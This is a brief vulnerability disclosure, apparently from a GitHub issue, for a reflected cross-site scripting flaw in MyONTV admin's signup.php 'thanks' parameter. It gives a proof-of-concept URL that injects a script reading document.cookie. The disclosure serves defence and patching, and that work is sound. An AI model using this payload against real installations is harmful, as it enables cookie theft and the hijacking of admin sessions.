# MyONTV admin 2024 Reflective XSS Vulnerability

| Field | Value |
| --- | --- |
| Product | MyONTV admin |
| Version | 2024 |
| CVE | — |
| Vulnerability type | Reflected XSS |
| Status | closed |
| Original issue | [#15](https://github.com/Hebing123/cve/issues/15) |

---

### **Summary**
MyONTV admin has a reflective cross-site vulnerability.
### **Details**
MyONTV-Admin has a reflection cross-site attack vulnerability caused by signup.php directly referencing the "thanks" parameter without filtering.
### **Proof of Concept (POC)**
http://ip:port/signup.php?thanks=%22%3E%3CScRiPt%3Ealert(document.cookie)%3C/ScRiPt%3E
![image](https://github.com/Hebing123/cve/assets/66168888/081fa65c-7d31-4f50-b20a-2b3e0699ba28)
![1705332254631](https://github.com/Hebing123/cve/assets/66168888/ebb138bf-dad7-451b-8b07-7a367dc698d7)
### **Impact**
If a user or administrator accesses the malicious url, the cookie may be obtained by an attacker.

